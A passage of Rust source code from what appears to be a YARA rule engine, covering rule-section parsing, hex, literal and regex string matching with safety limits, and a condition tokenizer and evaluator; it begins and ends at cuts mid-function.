    let mut cond_slice = "";

    // Find top-level section headers: meta:, strings:, condition:
    let headers = find_section_headers(body);
    for idx in 0..headers.len() {
        let (kind, content_start) = headers[idx];
        let content_end = if idx + 1 < headers.len() {
            headers[idx + 1].1 - headers[idx + 1].0.len() - 1
        } else {
            body.len()
        };
        let slice = body[content_start..content_end].trim();
        match kind {
            "meta" => meta_slice = slice,
            "strings" => strings_slice = slice,
            "condition" => cond_slice = slice,
            _ => {}
        }
    }

    if cond_slice.is_empty() {
        return Err(format!("rule '{name}' missing condition section"));
    }

    let meta = parse_meta_section(meta_slice);
    let strings = parse_strings_section(strings_slice)?;

    Ok(YaraRule {
        name,
        tags,
        meta,
        strings,
        condition: cond_slice.to_string(),
    })
}

fn find_section_headers(body: &str) -> Vec<(&'static str, usize)> {
    let mut found = Vec::new();
    let bytes = body.as_bytes();
    let len = bytes.len();
    let mut i = 0;
    let mut in_str = false;
    let mut in_regex = false;
    let mut brace_depth = 0usize;

    while i < len {
        let b = bytes[i];
        if b >= 0x80 {
            i += next_char_len(body, i);
            continue;
        }
        if in_str {
            if b == b'\\' && i + 1 < len {
                i += 1;
                i += next_char_len(body, i);
                continue;
            }
            if b == b'"' {
                in_str = false;
            }
            i += 1;
            continue;
        }
        if in_regex {
            if b == b'\\' && i + 1 < len {
                i += 1;
                i += next_char_len(body, i);
                continue;
            }
            if b == b'/' {
                in_regex = false;
            }
            i += 1;
            continue;
        }
        match b {
            b'"' => {
                in_str = true;
                i += 1;
                continue;
            }
            b'/' if body
                .get(..i)
                .map(|p| p.trim_end().ends_with('='))
                .unwrap_or(false) =>
            {
                in_regex = true;
                i += 1;
                continue;
            }
            b'{' => {
                brace_depth += 1;
                i += 1;
                continue;
            }
            b'}' => {
                brace_depth = brace_depth.saturating_sub(1);
                i += 1;
                continue;
            }
            _ => {}
        }

        if brace_depth == 0 {
            let at_boundary =
                i == 0 || (!bytes[i - 1].is_ascii_alphanumeric() && bytes[i - 1] != b'_');
            if at_boundary {
                let mut matched_kw = false;
                for &(kw, label) in &[
                    ("meta:", "meta"),
                    ("strings:", "strings"),
                    ("condition:", "condition"),
                ] {
                    if bytes[i..].starts_with(kw.as_bytes()) {
                        found.push((label, i + kw.len()));
                        i += kw.len();
                        matched_kw = true;
                        break;
                    }
                }
                if matched_kw {
                    continue;
                }
            }
        }
        i += 1;
    }
    found
}

fn parse_meta_section(src: &str) -> BTreeMap<String, MetaValue> {
    let mut map = BTreeMap::new();
    let bytes = src.as_bytes();
    let mut pos = 0;
    while pos < bytes.len() {
        skip_ws(bytes, &mut pos);
        if pos >= bytes.len() {
            break;
        }
        let Some(key) = read_ident(src, &mut pos) else {
            pos += next_char_len(src, pos);
            continue;
        };
        skip_ws(bytes, &mut pos);
        if pos >= bytes.len() || bytes[pos] != b'=' {
            continue;
        }
        pos += 1;
        skip_ws(bytes, &mut pos);
        if pos >= bytes.len() {
            break;
        }
        if bytes[pos] == b'"' {
            if let Ok(raw) = parse_quoted_bytes(src, &mut pos) {
                map.insert(
                    key,
                    MetaValue::Str(String::from_utf8_lossy(&raw).into_owned()),
                );
            }
        } else {
            let start = pos;
            while pos < bytes.len() && !bytes[pos].is_ascii_whitespace() {
                pos += next_char_len(src, pos);
            }
            let tok = src.get(start..pos).unwrap_or("");
            if tok == "true" {
                map.insert(key, MetaValue::Bool(true));
            } else if tok == "false" {
                map.insert(key, MetaValue::Bool(false));
            } else if let Ok(n) = tok.parse::<i64>() {
                map.insert(key, MetaValue::Int(n));
            } else {
                map.insert(key, MetaValue::Str(tok.to_string()));
            }
        }
    }
    map
}

fn parse_quoted_bytes(src: &str, pos: &mut usize) -> Result<Vec<u8>, String> {
    let bytes = src.as_bytes();
    if *pos >= bytes.len() || bytes[*pos] != b'"' {
        return Err("expected '\"'".to_string());
    }
    *pos += 1;
    let mut out = Vec::new();
    while *pos < bytes.len() {
        let b = bytes[*pos];
        if b == b'"' {
            *pos += 1;
            return Ok(out);
        }
        if out.len() >= MAX_STRING_LITERAL_BYTES {
            return Err(format!(
                "string literal exceeds maximum length ({MAX_STRING_LITERAL_BYTES} bytes)"
            ));
        }
        if b == b'\\' && *pos + 1 < bytes.len() {
            *pos += 1;
            let esc = bytes[*pos];
            match esc {
                b'n' => out.push(b'\n'),
                b'r' => out.push(b'\r'),
                b't' => out.push(b'\t'),
                b'\\' => out.push(b'\\'),
                b'"' => out.push(b'"'),
                b'x' if *pos + 2 < bytes.len()
                    && bytes[*pos + 1].is_ascii_hexdigit()
                    && bytes[*pos + 2].is_ascii_hexdigit() =>
                {
                    let hex_str = &src[*pos + 1..*pos + 3];
                    if let Ok(v) = u8::from_str_radix(hex_str, 16) {
                        out.push(v);
                        *pos += 2;
                    } else {
                        out.push(b'x');
                    }
                }
                other => out.push(other),
            }
            *pos += 1;
        } else {
            out.push(b);
            *pos += 1;
        }
    }
    Err("unterminated string literal".to_string())
}

fn parse_hex_pattern(inner: &str) -> Result<Vec<HexToken>, String> {
    let mut tokens = Vec::new();
    let bytes = inner.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        while i < bytes.len() && bytes[i].is_ascii_whitespace() {
            i += 1;
        }
        if i >= bytes.len() {
            break;
        }
        if tokens.len() >= MAX_HEX_TOKENS {
            return Err(format!(
                "hex pattern exceeds maximum token limit ({MAX_HEX_TOKENS})"
            ));
        }
        if bytes[i] == b'[' {
            let start = i + 1;
            let end = inner[start..]
                .find(']')
                .map(|o| start + o)
                .ok_or_else(|| "unclosed '[' in hex pattern".to_string())?;
            let spec = inner[start..end].trim();
            if let Some((a, b)) = spec.split_once('-') {
                let min = a.trim().parse::<usize>().unwrap_or(0).min(MAX_HEX_JUMP);
                let max = b
                    .trim()
                    .parse::<usize>()
                    .unwrap_or(min.max(64))
                    .clamp(min, MAX_HEX_JUMP);
                tokens.push(HexToken::Jump(min, max));
            } else {
                let n = spec.parse::<usize>().unwrap_or(0).min(MAX_HEX_JUMP);
                tokens.push(HexToken::Jump(n, n));
            }
            i = end + 1;
            continue;
        }
        if i + 1 < bytes.len() && bytes[i] < 0x80 && bytes[i + 1] < 0x80 {
            let hi = bytes[i] as char;
            let lo = bytes[i + 1] as char;
            if hi == '?' && lo == '?' {
                tokens.push(HexToken::Any);
                i += 2;
                continue;
            }
            if hi == '?' && lo.is_ascii_hexdigit() {
                let val = lo.to_digit(16).unwrap() as u8;
                tokens.push(HexToken::Masked(val, 0x0F));
                i += 2;
                continue;
            }
            if hi.is_ascii_hexdigit() && lo == '?' {
                let val = (hi.to_digit(16).unwrap() as u8) << 4;
                tokens.push(HexToken::Masked(val, 0xF0));
                i += 2;
                continue;
            }
            if hi.is_ascii_hexdigit() && lo.is_ascii_hexdigit() {
                let val =
                    ((hi.to_digit(16).unwrap() as u8) << 4) | (lo.to_digit(16).unwrap() as u8);
                tokens.push(HexToken::Byte(val));
                i += 2;
                continue;
            }
        }
        let preview: String = inner.get(i..).unwrap_or("").chars().take(8).collect();
        return Err(format!("invalid hex token near '{preview}'"));
    }
    Ok(tokens)
}

fn parse_strings_section(src: &str) -> Result<Vec<YaraStringDef>, String> {
    let mut defs = Vec::new();
    let mut regex_in_rule = 0usize;
    let bytes = src.as_bytes();
    let mut pos = 0;

    while pos < bytes.len() {
        skip_ws(bytes, &mut pos);
        if pos >= bytes.len() {
            break;
        }
        if bytes[pos] != b'$' {
            pos += next_char_len(src, pos);
            continue;
        }
        if defs.len() >= MAX_STRINGS_PER_RULE {
            return Err(format!(
                "rule exceeds maximum string count ({MAX_STRINGS_PER_RULE})"
            ));
        }
        let id_start = pos;
        pos += 1;
        while pos < bytes.len() && (bytes[pos].is_ascii_alphanumeric() || bytes[pos] == b'_') {
            pos += 1;
        }
        let id = src[id_start..pos].to_string();
        skip_ws(bytes, &mut pos);
        if pos >= bytes.len() || bytes[pos] != b'=' {
            return Err(format!("expected '=' after {id}"));
        }
        pos += 1;
        skip_ws(bytes, &mut pos);
        if pos >= bytes.len() {
            return Err(format!("unexpected end of strings section after {id}"));
        }

        let kind = match bytes[pos] {
            b'"' => {
                let raw = parse_quoted_bytes(src, &mut pos)?;
                let mut nocase = false;
                let mut ascii = false;
                let mut wide = false;
                let mut fullword = false;
                loop {
                    skip_ws(bytes, &mut pos);
                    let Some(m) = peek_ident(src, pos) else {
                        break;
                    };
                    match m.as_str() {
                        "nocase" => {
                            nocase = true;
                            pos += m.len();
                        }
                        "ascii" => {
                            ascii = true;
                            pos += m.len();
                        }
                        "wide" => {
                            wide = true;
                            pos += m.len();
                        }
                        "fullword" => {
                            fullword = true;
                            pos += m.len();
                        }
                        _ => break,
                    }
                }
                if !ascii && !wide {
                    ascii = true;
                }
                StringPatternKind::Text {
                    bytes: raw,
                    nocase,
                    ascii,
                    wide,
                    fullword,
                }
            }
            b'{' => {
                let start = pos + 1;
                let end = src[start..]
                    .find('}')
                    .map(|o| start + o)
                    .ok_or_else(|| format!("unclosed '{{' in hex string {id}"))?;
                let tokens = parse_hex_pattern(&src[start..end])?;
                pos = end + 1;
                StringPatternKind::Hex(tokens)
            }
            b'/' => {
                pos += 1;
                let start = pos;
                while pos < bytes.len() {
                    if bytes[pos] >= 0x80 {
                        pos += next_char_len(src, pos);
                        continue;
                    }
                    if bytes[pos] == b'\\' && pos + 1 < bytes.len() {
                        pos += 1;
                        pos += next_char_len(src, pos);
                        continue;
                    }
                    if bytes[pos] == b'/' {
                        break;
                    }
                    pos += 1;
                }
                if pos >= bytes.len() {
                    return Err(format!("unterminated regex in {id}"));
                }
                let pattern = src[start..pos].to_string();
                pos += 1; // skip closing '/'
                let mut nocase = false;
                let mut wide = false;
                // Inline regex flags like `/foo/i` or `/foo/is`
                while pos < bytes.len() && bytes[pos].is_ascii_alphabetic() {
                    if bytes[pos] == b'i' {
                        nocase = true;
                    }
                    pos += 1;
                }
                loop {
                    skip_ws(bytes, &mut pos);
                    let Some(m) = peek_ident(src, pos) else {
                        break;
                    };
                    match m.as_str() {
                        "nocase" => {
                            nocase = true;
                            pos += m.len();
                        }
                        "ascii" => {
                            pos += m.len();
                        }
                        "wide" => {
                            wide = true;
                            pos += m.len();
                        }
                        "fullword" => {
                            pos += m.len();
                        }
                        _ => break,
                    }
                }
                regex_in_rule += 1;
                if regex_in_rule > MAX_REGEXES_PER_RULE {
                    return Err(format!(
                        "rule exceeds maximum regex count ({MAX_REGEXES_PER_RULE})"
                    ));
                }
                StringPatternKind::Regex {
                    pattern,
                    nocase,
                    wide,
                }
            }
            other => {
                return Err(format!(
                    "unexpected string value starter '{}' for {id}",
                    other as char
                ));
            }
        };

        defs.push(YaraStringDef { id, kind });
    }
    Ok(defs)
}

fn format_snippet(data: &[u8], offset: usize, len: usize) -> String {
    let end = offset.saturating_add(len).min(data.len());
    let slice = &data[offset..end];
    let max_preview = slice.len().min(80);
    let printable = slice[..max_preview]
        .iter()
        .filter(|&&b| (0x20..=0x7E).contains(&b))
        .count();
    if max_preview > 0 && printable * 10 >= max_preview * 7 {
        let mut s: String = slice[..max_preview]
            .iter()
            .map(|&b| {
                if (0x20..=0x7E).contains(&b) {
                    b as char
                } else {
                    '.'
                }
            })
            .collect();
        if slice.len() > max_preview {
            s.push_str("...");
        }
        s
    } else {
        let hex_preview: Vec<String> = slice[..slice.len().min(24)]
            .iter()
            .map(|b| format!("{b:02X}"))
            .collect();
        hex_preview.join(" ")
    }
}

fn is_word_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_'
}

fn find_literal_matches(
    data: &[u8],
    needle: &[u8],
    nocase: bool,
    fullword: bool,
    id: &str,
    limit: usize,
    out: &mut Vec<StringMatch>,
) {
    if needle.is_empty() || data.len() < needle.len() {
        return;
    }
    let lower_needle: Vec<u8> = if nocase {
        needle.iter().map(|b| b.to_ascii_lowercase()).collect()
    } else {
        needle.to_vec()
    };
    let nlen = lower_needle.len();
    for i in 0..=data.len() - nlen {
        let matched = if nocase {
            data[i..i + nlen]
                .iter()
                .zip(&lower_needle)
                .all(|(&a, &b)| a.to_ascii_lowercase() == b)
        } else {
            &data[i..i + nlen] == lower_needle.as_slice()
        };
        if matched {
            if fullword {
                let left_ok = i == 0 || !is_word_byte(data[i - 1]);
                let right_ok = i + nlen == data.len() || !is_word_byte(data[i + nlen]);
                if !left_ok || !right_ok {
                    continue;
                }
            }
            out.push(StringMatch {
                id: id.to_string(),
                offset: i,
                length: nlen,
                snippet: format_snippet(data, i, nlen),
            });
            if out.len() >= limit {
                return;
            }
        }
    }
}

fn compile_hex_to_regex(tokens: &[HexToken]) -> Option<Regex> {
    if tokens.is_empty() || tokens.len() > MAX_HEX_TOKENS {
        return None;
    }
    let mut pat = String::with_capacity(tokens.len() * 6);
    for tok in tokens {
        match *tok {
            HexToken::Byte(b) => {
                pat.push_str(&format!("\\x{b:02x}"));
            }
            HexToken::Any => {
                pat.push('.');
            }
            HexToken::Masked(val, mask) => {
                if (val & !mask) != 0 {
                    return None;
                }
                pat.push('[');
                for b in 0u8..=255 {
                    if (b & mask) == val {
                        pat.push_str(&format!("\\x{b:02x}"));
                    }
                }
                pat.push(']');
            }
            HexToken::Jump(min, max) => {
                let cmin = min.min(MAX_HEX_JUMP);
                let cmax = max.min(MAX_HEX_JUMP);
                if cmin > cmax {
                    return None;
                }
                pat.push_str(&format!(".{{{cmin},{cmax}}}?"));
            }
        }
    }
    RegexBuilder::new(&pat)
        .unicode(false)
        .dot_matches_new_line(true)
        .size_limit(MAX_REGEX_SIZE_LIMIT)
        .dfa_size_limit(MAX_REGEX_SIZE_LIMIT)
        .build()
        .ok()
}

/// Iterative explicit-stack hex pattern matcher (zero recursion; strictly bounded by
/// `MAX_HEX_STEPS` and `MAX_HEX_STACK_FRAMES`).
fn match_hex_from_iterative(
    data: &[u8],
    start_pos: usize,
    tokens: &[HexToken],
    steps: &mut usize,
) -> Option<usize> {
    let mut stack: Vec<(usize, usize)> = Vec::with_capacity(64);
    stack.push((0, start_pos));

    while let Some((mut tok_idx, mut pos)) = stack.pop() {
        loop {
            *steps = steps.saturating_add(1);
            if *steps > MAX_HEX_STEPS {
                return None;
            }
            if tok_idx >= tokens.len() {
                return Some(pos);
            }
            match tokens[tok_idx] {
                HexToken::Byte(b) => {
                    if pos < data.len() && data[pos] == b {
                        tok_idx += 1;
                        pos += 1;
                    } else {
                        break;
                    }
                }
                HexToken::Masked(val, mask) => {
                    if pos < data.len() && (data[pos] & mask) == val {
                        tok_idx += 1;
                        pos += 1;
                    } else {
                        break;
                    }
                }
                HexToken::Any => {
                    if pos < data.len() {
                        tok_idx += 1;
                        pos += 1;
                    } else {
                        break;
                    }
                }
                HexToken::Jump(min, max) => {
                    let capped_min = min.min(MAX_HEX_JUMP);
                    let capped_max = max.min(MAX_HEX_JUMP);
                    if capped_min > capped_max {
                        break;
                    }
                    let cap = capped_max.min(data.len().saturating_sub(pos));
                    if capped_min > cap {
                        break;
                    }
                    // Push in reverse so the shortest jump is evaluated first.
                    for step in (capped_min..=cap).rev() {
                        if stack.len() >= MAX_HEX_STACK_FRAMES {
                            break;
                        }
                        stack.push((tok_idx + 1, pos + step));
                    }
                    break;
                }
            }
        }
    }
    None
}

fn compile_yara_regex(pattern: &str, nocase: bool) -> Result<Regex, regex::Error> {
    RegexBuilder::new(pattern)
        .case_insensitive(nocase)
        .unicode(false)
        .size_limit(MAX_REGEX_SIZE_LIMIT)
        .dfa_size_limit(MAX_REGEX_SIZE_LIMIT)
        .build()
}

fn find_hex_matches_with_status(
    tokens: &[HexToken],
    compiled_regex: Option<&Regex>,
    id: &str,
    data: &[u8],
    limit: usize,
) -> (Vec<StringMatch>, bool) {
    let mut matches = Vec::new();
    if tokens.is_empty() || data.is_empty() {
        return (matches, false);
    }

    // Prefer linear-time Thompson NFA/DFA matching so decoy padding cannot trigger
    // backtracking step exhaustion.
    if let Some(re) = compiled_regex {
        let mut search_pos = 0usize;
        while search_pos <= data.len() && matches.len() < limit {
            match re.find_at(data, search_pos) {
                Some(m) => {
                    let start = m.start();
                    let len = m.len();
                    matches.push(StringMatch {
                        id: id.to_string(),
                        offset: start,
                        length: len,
                        snippet: format_snippet(data, start, len),
                    });
                    if start >= data.len() {
                        break;
                    }
                    search_pos = start + 1;
                }
                None => break,
            }
        }
        return (matches, false);
    }

    // Bounded iterative fallback if hex pattern could not be compiled as a regex.
    let mut total_steps = 0usize;
    let mut truncated = false;
    for i in 0..data.len() {
        if total_steps >= MAX_HEX_TOTAL_STEPS {
            truncated = true;
            break;
        }
        match tokens[0] {
            HexToken::Byte(b) if data[i] != b => continue,
            HexToken::Masked(val, mask) if (data[i] & mask) != val => continue,
            _ => {}
        }
        let mut steps = 0usize;
        let hit = match_hex_from_iterative(data, i, tokens, &mut steps);
        total_steps = total_steps.saturating_add(steps);
        if let Some(end) = hit {
            let len = end.saturating_sub(i);
            matches.push(StringMatch {
                id: id.to_string(),
                offset: i,
                length: len,
                snippet: format_snippet(data, i, len),
            });
            if matches.len() >= limit {
                break;
            }
        }
    }
    (matches, truncated)
}

fn find_hex_matches(tokens: &[HexToken], id: &str, data: &[u8], limit: usize) -> Vec<StringMatch> {
    let compiled = compile_hex_to_regex(tokens);
    find_hex_matches_with_status(tokens, compiled.as_ref(), id, data, limit).0
}

fn find_regex_matches_compiled(
    re: &Regex,
    wide: bool,
    id: &str,
    data: &[u8],
    limit: usize,
) -> Vec<StringMatch> {
    let mut matches = Vec::new();
    let mut seen_spans: HashSet<(usize, usize)> = HashSet::new();

    for m in re.find_iter(data) {
        if seen_spans.insert((m.start(), m.len())) {
            matches.push(StringMatch {
                id: id.to_string(),
                offset: m.start(),
                length: m.len(),
                snippet: format_snippet(data, m.start(), m.len()),
            });
            if matches.len() >= limit {
                break;
            }
        }
    }
    if wide && matches.len() < limit {
        // Scan contiguous UTF-16LE ASCII runs (high byte == 0x00) at BOTH even and odd byte
        // alignments, splitting runs on any non-null high byte so reported offsets remain exact.
        for align in 0..2usize {
            if matches.len() >= limit || data.len() < align + 2 {
                break;
            }
            let mut i = align;
            let mut run_buf: Vec<u8> = Vec::new();
            let mut run_start = align;

            let flush_run = |run_buf: &mut Vec<u8>,
                             run_start: usize,
                             matches: &mut Vec<StringMatch>,
                             seen_spans: &mut HashSet<(usize, usize)>| {
                if run_buf.is_empty() || matches.len() >= limit {
                    run_buf.clear();
                    return;
                }
                for m in re.find_iter(run_buf) {
                    let file_off = run_start + m.start() * 2;
                    let file_len = m.len() * 2;
                    if seen_spans.insert((file_off, file_len)) {
                        matches.push(StringMatch {
                            id: id.to_string(),
                            offset: file_off,
                            length: file_len,
                            snippet: format_snippet(run_buf, m.start(), m.len()),
                        });
                        if matches.len() >= limit {
                            break;
                        }
                    }
                }
                run_buf.clear();
            };

            while i + 1 < data.len() {
                if data[i + 1] == 0x00 {
                    if run_buf.is_empty() {
                        run_start = i;
                    }
                    run_buf.push(data[i]);
                } else if !run_buf.is_empty() {
                    flush_run(&mut run_buf, run_start, &mut matches, &mut seen_spans);
                    if matches.len() >= limit {
                        break;
                    }
                }
                i += 2;
            }
            flush_run(&mut run_buf, run_start, &mut matches, &mut seen_spans);
        }
    }
    matches
}

fn find_string_matches(def: &YaraStringDef, data: &[u8], limit: usize) -> Vec<StringMatch> {
    let mut matches = Vec::new();
    match &def.kind {
        StringPatternKind::Text {
            bytes,
            nocase,
            ascii,
            wide,
            fullword,
        } => {
            if *ascii {
                let out = &mut matches;
                find_literal_matches(data, bytes, *nocase, *fullword, &def.id, limit, out);
            }
            if *wide {
                let mut wide_bytes = Vec::with_capacity(bytes.len() * 2);
                for &b in bytes {
                    wide_bytes.push(b);
                    wide_bytes.push(0x00);
                }
                let mut found = Vec::new();
                let out = &mut found;
                find_literal_matches(data, &wide_bytes, *nocase, *fullword, &def.id, limit, out);
                matches.append(out);
            }
        }
        StringPatternKind::Hex(tokens) => {
            matches = find_hex_matches(tokens, &def.id, data, limit);
        }
        StringPatternKind::Regex {
            pattern,
            nocase,
            wide,
        } => {
            if let Ok(re) = compile_yara_regex(pattern, *nocase) {
                matches = find_regex_matches_compiled(&re, *wide, &def.id, data, limit);
            }
        }
    }
    matches
}

// ---------- Condition Lexer & Recursive-Descent Evaluator ----------

#[derive(Debug, Clone, PartialEq, Eq)]
enum CondTok {
    LParen,
    RParen,
    Comma,
    And,
    Or,
    Not,
    Of,
    Any,
    All,
    NoneKw,
    Them,
    Filesize,
    True,
    False,
    Eq,
    Ne,
    Lt,
    Le,
    Gt,
    Ge,
    Int(i64),
    StringRef(String),    // $a
    StringWild(String),   // $prefix*
    StringCount(String),  // #a
    StringOffset(String), // @a
    DotDot,               // range separator
    Ident(String),        // uint16, uint32, etc.
}

/// How many matches of a string a condition needs to count.
fn match_limit(condition: &[CondTok]) -> usize {
    condition
        .windows(3)
        .filter_map(|part| match part {
            [CondTok::StringCount(_), _, CondTok::Int(n)]
            | [CondTok::Int(n), _, CondTok::StringCount(_)] => usize::try_from(*n).ok(),
            _ => None,
        })
        .map(|n| n.saturating_add(1).min(MAX_COUNTED_MATCHES))
        .max()
        .unwrap_or(0)
        .max(MAX_MATCHES_PER_STRING)
}

fn tokenize_condition(cond: &str) -> Result<Vec<CondTok>, String> {
    let mut toks = Vec::new();
    let bytes = cond.as_bytes();
    let len = bytes.len();
    let mut i = 0;

    while i < len {
        let b = bytes[i];
        if b.is_ascii_whitespace() {
            i += 1;
            continue;
        }
        if toks.len() >= MAX_COND_TOKENS {
            return Err(format!(
                "condition exceeds maximum token limit ({MAX_COND_TOKENS})"
            ));
        }
        match b {
            b'(' => {
                toks.push(CondTok::LParen);
                i += 1;
            }
            b')' => {
                toks.push(CondTok::RParen);
                i += 1;
            }
            b',' => {
                toks.push(CondTok::Comma);
                i += 1;
            }
            b'.' if i + 1 < len && bytes[i + 1] == b'.' => {
                toks.push(CondTok::DotDot);
                i += 2;
            }
            b'=' if i + 1 < len && bytes[i + 1] == b'=' => {
                toks.push(CondTok::Eq);
                i += 2;
            }
            b'!' if i + 1 < len && bytes[i + 1] == b'=' => {
                toks.push(CondTok::Ne);
                i += 2;
            }
            b'<' if i + 1 < len && bytes[i + 1] == b'=' => {
                toks.push(CondTok::Le);
                i += 2;
            }
            b'<' => {
                toks.push(CondTok::Lt);
                i += 1;
            }
            b'>' if i + 1 < len && bytes[i + 1] == b'=' => {
                toks.push(CondTok::Ge);
                i += 2;
            }
            b'>' => {
                toks.push(CondTok::Gt);
                i += 1;
            }
            b'$' | b'#' | b'@' => {
                let prefix = b;
                i += 1;
                let start = i;
                while i < len && (bytes[i].is_ascii_alphanumeric() || bytes[i] == b'_') {
                    i += 1;
                }
                let name = format!("${}", &cond[start..i]);
                if prefix == b'$' && i < len && bytes[i] == b'*' {
                    i += 1;
                    toks.push(CondTok::StringWild(name));
                } else if prefix == b'$' {
                    toks.push(CondTok::StringRef(name));
                } else if prefix == b'#' {
                    toks.push(CondTok::StringCount(name));
                } else {
                    toks.push(CondTok::StringOffset(name));
                }
            }
            b'0'..=b'9' => {
                let start = i;
                let val: i64 =
                    if b == b'0' && i + 1 < len && (bytes[i + 1] == b'x' || bytes[i + 1] == b'X') {
                        i += 2;
                        let hex_start = i;
                        while i < len && bytes[i].is_ascii_hexdigit() {
                            i += 1;
                        }
                        i64::from_str_radix(&cond[hex_start..i], 16)
                            .map_err(|_| format!("invalid hex int '{}'", &cond[start..i]))?
                    } else {
                        while i < len && bytes[i].is_ascii_digit() {
                            i += 1;
                        }
                        let base = cond[start..i]
                            .parse::<i64>()
                            .map_err(|_| format!("invalid int '{}'", &cond[start..i]))?;
                        if i + 2 <= len && bytes[i..i + 2].eq_ignore_ascii_case(b"KB") {
                            i += 2;
                            base.saturating_mul(1024)
                        } else if i + 2 <= len && bytes[i..i + 2].eq_ignore_ascii_case(b"MB") {
                            i += 2;
                            base.saturating_mul(1024 * 1024)
                        } else {
                            base
                        }
                    };
                toks.push(CondTok::Int(val));
            }
            _ if b.is_ascii_alphabetic() || b == b'_' => {
                let start = i;
                while i < len && (bytes[i].is_ascii_alphanumeric() || bytes[i] == b'_') {
                    i += 1;
                }
                let word = &cond[start..i];
                let tok = match word {
                    "and" => CondTok::And,
                    "or" => CondTok::Or,
                    "not" => CondTok::Not,
                    "of" => CondTok::Of,
                    "any" => CondTok::Any,
                    "all" => CondTok::All,
                    "none" => CondTok::NoneKw,
                    "them" => CondTok::Them,
                    "filesize" => CondTok::Filesize,
                    "true" => CondTok::True,
                    "false" => CondTok::False,
                    other => CondTok::Ident(other.to_string()),
                };
                toks.push(tok);
            }
            _ => {
                let ch = cond
                    .get(i..)
                    .and_then(|tail| tail.chars().next())
                    .unwrap_or(b as char);
                return Err(format!("unexpected character '{ch}' in condition"));
            }
        }
    }
    Ok(toks)
}

#[derive(Debug, Clone)]
enum MatchEntry {
    Span { offset: usize, length: usize },
    Full(StringMatch),
}

impl MatchEntry {
    fn offset(&self) -> usize {
        match self {
            Self::Span { offset, .. } => *offset,
            Self::Full(m) => m.offset,
        }
    }

    fn into_string_match(self, id: &str, data: &[u8]) -> StringMatch {
        match self {
            Self::Span { offset, length } => StringMatch {
                id: id.to_string(),
                offset,
                length,
                snippet: format_snippet(data, offset, length),
            },
            Self::Full(m) => m,
        }
    }
}

struct CondEval<'a> {
    toks: &'a [CondTok],
    pos: usize,
    depth: usize,
    data: &'a [u8],
    original_file_len: usize,
    string_order: &'a [String],
    matches: &'a BTreeMap<&'a str, Vec<MatchEntry>>,
    /// Strings that may occur more often than `matches` shows.
    cut_short: &'a HashSet<&'a str>,
    /// What to take for true when a string in `cut_short` leaves the answer open.
    assume: bool,
    /// Set when that happened.
    unsure: bool,
}

#[derive(Debug, Clone, Copy)]
enum EvalVal {
    Bool(bool),
    Int(i64),
}

impl EvalVal {
    fn as_bool(self) -> bool {
        match self {
            EvalVal::Bool(b) => b,
            EvalVal::Int(n) => n != 0,
        }
    }

    fn as_int(self) -> i64 {
        match self {
            EvalVal::Int(n) => n,
            EvalVal::Bool(b) => i64::from(b),
        }
    }
}

impl<'a> CondEval<'a> {
    fn peek(&self) -> Option<&'a CondTok> {
        self.toks.get(self.pos)
    }

    fn next(&mut self) -> Option<&'a CondTok> {
        if let Some(t) = self.toks.get(self.pos) {
            self.pos += 1;
            Some(t)
        } else {
            None
        }
    }

    fn enter_depth(&mut self) -> Result<(), String> {
        self.depth += 1;
        if self.depth > MAX_COND_DEPTH {
            return Err(format!(
                "condition recursion depth exceeds safety limit ({MAX_COND_DEPTH})"
            ));
        }
        Ok(())
    }

    /// Evaluate the whole condition. Stopping early would silently drop the rest of the rule:
    /// `$mz at 0 and $evil` would become just `$mz`.
    fn parse_condition(&mut self) -> Result<EvalVal, String> {
        let val = self.parse_or()?;
        match self.peek() {
            None => Ok(val),
            Some(tok) => Err(format!("unsupported syntax at {tok:?} in condition")),
        }
    }

    /// Handle `at <offset>` and `in (<from>..<to>)` after a string.
    fn parse_string_position(&mut self, id: &str) -> Result<Option<bool>, String> {
        let word = match self.peek() {
            Some(CondTok::Ident(w)) if w == "at" || w == "in" => w.as_str(),
            _ => return Ok(None),
        };
        self.next();
        let (from, to) = if word == "at" {
            let at = self.parse_primary()?.as_int();
            (at, at)
        } else {
            if !matches!(self.next(), Some(CondTok::LParen)) {
                return Err("expected '(' after 'in'".to_string());
            }
            let from = self.parse_primary()?.as_int();
            if !matches!(self.next(), Some(CondTok::DotDot)) {
                return Err("expected '..' in range".to_string());
            }
            let to = self.parse_primary()?.as_int();
            if !matches!(self.next(), Some(CondTok::RParen)) {
                return Err("expected ')' after range".to_string());
            }
            (from, to)
        };
        let found = self.matches.get(id).map_or(&[][..], Vec::as_slice);
        let mut hit = found
            .iter()
            .any(|m| (from..=to).contains(&(m.offset() as i64)));
        if !hit && self.cut_short.contains(id) {
            // Matches were kept in order, so nothing is missing before the last of them.
            let covered = found.is_sorted_by_key(MatchEntry::offset)
                && found.last().is_some_and(|last| to <= last.offset() as i64);
            if !covered {
                self.unsure = true;
                hit = self.assume;
            }
        }
        Ok(Some(hit))
    }

    fn parse_or(&mut self) -> Result<EvalVal, String> {
        self.enter_depth()?;
        let res = (|| {
            let mut lhs = self.parse_and()?;
            while matches!(self.peek(), Some(CondTok::Or)) {
                self.next();
                let rhs = self.parse_and()?;
                lhs = EvalVal::Bool(lhs.as_bool() || rhs.as_bool());
            }
            Ok(lhs)
        })();
        self.depth -= 1;
        res
    }

    fn parse_and(&mut self) -> Result<EvalVal, String> {
        let mut lhs = self.parse_not()?;
        while matches!(self.peek(), Some(CondTok::And)) {
            self.next();
            let rhs = self.parse_not()?;
            lhs = EvalVal::Bool(lhs.as_bool() && rhs.as_bool());
        }
        Ok(lhs)
    }

    fn parse_not(&mut self) -> Result<EvalVal, String> {
        self.enter_depth()?;
        let res = if matches!(self.peek(), Some(CondTok::Not)) {
            self.next();
            self.parse_not().map(|v| EvalVal::Bool(!v.as_bool()))
        } else {
            self.parse_cmp()
        };
        self.depth -= 1;
        res
    }

    /// How many matches were kept of the string counted next, if there may be more.
    fn open_count(&self) -> Option<i64> {
        match self.peek() {
            Some(CondTok::StringCount(id)) if self.cut_short.contains(id.as_str()) => {
                Some(self.matches.get(id.as_str()).map_or(0, Vec::len) as i64)
            }
            _ => None,
        }
    }

    fn parse_cmp(&mut self) -> Result<EvalVal, String> {
        let open_lhs = self.open_count();
        let lhs = self.parse_primary()?;
        let op = match self.peek() {
            Some(
                t @ (CondTok::Eq
                | CondTok::Ne
                | CondTok::Lt
                | CondTok::Le
                | CondTok::Gt
                | CondTok::Ge),
            ) => t,
            _ => return Ok(lhs),
        };
        self.next();
        let open_rhs = self.open_count();
        let rhs = self.parse_primary()?;
        let a = lhs.as_int();
        let b = rhs.as_int();
        let res = match op {
